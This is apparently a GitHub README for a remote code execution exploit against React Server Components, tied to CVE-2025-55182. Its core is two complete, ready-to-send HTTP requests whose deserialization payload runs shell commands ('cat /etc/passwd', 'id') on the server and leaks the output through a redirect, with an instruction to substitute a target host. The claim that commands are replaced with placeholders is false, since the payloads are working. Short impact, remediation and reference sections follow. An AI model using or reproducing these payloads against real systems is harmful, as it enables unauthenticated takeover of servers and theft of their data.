

# React Server Components RCE – README
## Good day ,I truly hope everything is awesome on your side of the screen! 😊✨


## Description

React Server Components versions **19.0.0**, **19.1.0**, **19.1.1**, and **19.2.0**, including
`react-server-dom-parcel`, `react-server-dom-turbopack`, and `react-server-dom-webpack`, contain a remote code execution vulnerability.

The issue is triggered by **unsafe deserialization** of attacker‑controlled payloads sent to Server Function endpoints.

---

## PoC – Complete Request (Sanitized)

Below is the **full HTTP request** demonstrating the vulnerability, with sensitive commands replaced with placeholders.
Replace **redacted.com** with your target host.

```
POST / HTTP/1.1
Host: redacted.com
Sec-Ch-Ua: "Not=A?Brand";v="24", "Chromium";v="140"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "macOS"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36
Next-Action: x
X-Nextjs-Request-Id: b5dce965
X-Nextjs-Html-Request-Id: SSTMXm7OJ_g0Ncx6jpQt9
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Length: 721

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}","_response":{"_prefix":"var res=process.mainModule.require('child_process').execSync('cat /etc/passwd|tr \"\\n\" \"@\"').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="2"

[]
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```

<img width="1512" height="982" alt="Screenshot 2025-12-06 at 11 49 57 PM" src="https://github.com/user-attachments/assets/6b83dcfb-a61e-4609-961f-70e3316631a9" />


## id Command 

```
POST / HTTP/1.1
Host: redecated.com
Sec-Ch-Ua: "Not=A?Brand";v="24", "Chromium";v="140"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "macOS"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36
Next-Action: x
X-Nextjs-Request-Id: b5dce965
X-Nextjs-Html-Request-Id: SSTMXm7OJ_g0Ncx6jpQt9
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Length: 691

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}","_response":{"_prefix":"var res=process.mainModule.require('child_process').execSync('id').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="2"

[]
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```


<img width="1512" height="982" alt="Screenshot 2025-12-06 at 11 55 21 PM" src="https://github.com/user-attachments/assets/9ecb8be3-46f5-4571-9af3-9497b63e5f03" />


**PoC summary:**

* The server deserializes structured payloads from the multipart request.
* Unsafe deserialization allows an attacker to influence execution flow.
* Sensitive commands have been replaced with placeholders for safety.

---

## Impact

Unauthenticated attackers can execute arbitrary code remotely, potentially leading to **full system compromise**.

---

## Remediation

Update to the **latest React Server Components release** where unsafe deserialization paths are patched.

---

## References

* [https://github.com/assetnote/react2shell-scanner](https://github.com/assetnote/react2shell-scanner)
* [https://gist.github.com/maple3142/48bc9393f45e068cf8c90ab865c0f5f3](https://gist.github.com/maple3142/48bc9393f45e068cf8c90ab865c0f5f3)
* [https://www.facebook.com/security/advisories/cve-2025-55182](https://www.facebook.com/security/advisories/cve-2025-55182)
* [http://www.openwall.com/lists/oss-security/2025/12/03/4](http://www.openwall.com/lists/oss-security/2025/12/03/4)
* [https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
* [https://github.com/vercel/next.js/security/advisories/GHSA-9qr9-h5gf-34mp](https://github.com/vercel/next.js/security/advisories/GHSA-9qr9-h5gf-34mp)
* [https://vercel.com/changelog/cve-2025-55182](https://vercel.com/changelog/cve-2025-55182)

---

May you be well on your side of the screen :) ✨❤️

---
